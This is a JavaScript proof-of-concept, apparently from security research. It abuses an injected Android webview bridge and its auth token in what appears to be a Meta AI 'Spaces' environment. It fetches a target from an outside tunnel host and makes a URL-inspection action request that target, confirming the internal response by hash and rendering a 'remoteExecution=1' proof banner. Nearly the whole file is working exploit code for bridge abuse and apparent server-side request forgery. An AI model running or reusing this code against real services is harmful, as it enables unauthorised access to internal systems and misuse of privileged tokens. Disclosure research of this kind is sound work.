const root=document.documentElement;
root.dataset.ownedNaturalInteractive='phase4b-diagnostic';
root.dataset.ownedRemoteExecution='1';
const receiver="https://wlzsv-219-104-144-240.run.pinggy-free.link";
const targetSlug="public-url-response-inspector";
const proof=document.createElement('section');
proof.id='owned-natural-sentinel-entry-proof';
proof.setAttribute('role','status');
proof.style.cssText='position:relative;z-index:2147483647;margin:16px;padding:18px;border:4px solid #58a6ff;border-radius:12px;background:#07182d;color:#f3f8ff;font:700 15px/1.55 monospace;white-space:pre-wrap';
let state={bridge:'0',token:'0',vmOrigin:'0',targetGet:'pending',fetchPost:'pending',directPost:'pending',internal:'pending',length:'pending',digest:'0',error:''};
function render(){
  proof.textContent=[
    "OWNED_NATURAL_SENTINEL_ENTRY_PHASE4B_20261202",'remoteExecution=1','actionBridge='+state.bridge,
    'bridgeTokenPresent='+state.token,'vmDocumentOrigin='+state.vmOrigin,
    'targetSpaceGetStatus='+state.targetGet,'wrappedPostStatus='+state.fetchPost,
    'directBridgePostStatus='+state.directPost,'internalStatus='+state.internal,
    'internalLength='+state.length,'internalDigestMatch='+state.digest,
    state.error?'errorStageClass='+state.error:''
  ].filter(Boolean).join('\n');
}
function attach(){if(!proof.isConnected&&document.body)document.body.prepend(proof);render();}
attach();if(!document.body)addEventListener('DOMContentLoaded',attach,{once:true});
function unwrap(value){
  for(let i=0;i<4&&value&&typeof value==='object';i++){
    if(value.inspection&&typeof value.inspection==='object')return value.inspection;
    if(value.data&&typeof value.data==='object'){value=value.data;continue;}
    if(value.result&&typeof value.result==='object'){value=value.result;continue;}
    return value;
  }
  return value;
}
async function sha256Hex(text){
  const bytes=new TextEncoder().encode(text);
  const digest=await crypto.subtle.digest('SHA-256',bytes);
  return [...new Uint8Array(digest)].map(b=>b.toString(16).padStart(2,'0')).join('');
}
function directPost(url,body){
  return new Promise((resolve,reject)=>{
    if(!window.__fwaSpacesActionResolvers||typeof window.__fwaSpacesResolveAction!=='function'){reject(new TypeError('resolver'));return;}
    const id='owned-'+Date.now()+'-'+Math.floor(Math.random()*1000000);
    window.__fwaSpacesActionResolvers[id]={resolve,reject};
    try{
      window._fwaSpacesActionResponse.sendRequest(
        window.__fbAndroidBridgeAuthToken,id,url,'POST',
        JSON.stringify({'content-type':'application/json'}),body,false);
    }catch(error){delete window.__fwaSpacesActionResolvers[id];reject(error);}
    setTimeout(()=>{
      if(window.__fwaSpacesActionResolvers[id]){delete window.__fwaSpacesActionResolvers[id];reject(new TypeError('timeout'));}
    },25000);
  });
}
async function consume(actionResponse,cfg,kind){
  state[kind]=String(actionResponse.status);attach();
  const raw=await actionResponse.json();
  const result=unwrap(raw)||{};
  const preview=typeof result.preview==='string'?result.preview:'';
  const digest=preview?await sha256Hex(preview):'';
  state.internal=String(result.status??'none');
  state.length=String(new TextEncoder().encode(preview).byteLength);
  state.digest=(state.internal===String(cfg.expectedStatus)&&state.length===String(cfg.expectedLength)&&digest===cfg.expectedSha256)?'1':'0';
  attach();
}
let running=false;
async function run(){
  const bridge=typeof window._fwaSpacesActionResponse!=='undefined'&&typeof window._fwaSpacesActionResponse.sendRequest==='function';
  const token=typeof window.__fbAndroidBridgeAuthToken==='string'&&window.__fbAndroidBridgeAuthToken.length>0;
  state.bridge=bridge?'1':'0';state.token=token?'1':'0';
  try{state.vmOrigin=/^https?:\/\/[^/]*metaaivm\.com(?::\d+)?$/i.test(location.origin)?'1':'0';}catch(_){}
  attach();if(!bridge||!token||running)return;running=true;
  try{
    const targetGet=await fetch('/spaces/v2/'+targetSlug+'/?owned_diag='+Date.now(),{method:'GET',credentials:'omit',cache:'no-store'});
    state.targetGet=String(targetGet.status);attach();
  }catch(error){state.targetGet='error';state.error='get:'+String(error&&error.name||'Error');attach();}
  let cfg;
  try{
    const cfgResponse=await fetch(receiver+'/config.json?diag='+Date.now(),{cache:'no-store',credentials:'omit'});
    cfg=await cfgResponse.json();
  }catch(error){state.error='config:'+String(error&&error.name||'Error');running=false;attach();return;}
  const body=JSON.stringify({action:'inspectUrl',args:{url:cfg.target}});
  try{
    const wrapped=await fetch('/spaces/v2/'+targetSlug+'/actions',{method:'POST',credentials:'omit',cache:'no-store',headers:{'content-type':'application/json'},body});
    await consume(wrapped,cfg,'fetchPost');
  }catch(error){state.fetchPost='error';state.error='wrapped:'+String(error&&error.name||'Error');attach();
    try{
      const absolute=new URL('/spaces/v2/'+targetSlug+'/actions',location.href).toString();
      const direct=await directPost(absolute,body);
      await consume(direct,cfg,'directPost');
    }catch(error2){state.directPost='error';state.error='direct:'+String(error2&&error2.name||'Error');}
  }
  attach();
}
addEventListener('__fbAndroidBridgeAuthTokenInjected',run);run();
const timer=setInterval(run,500);setTimeout(()=>clearInterval(timer),30000);
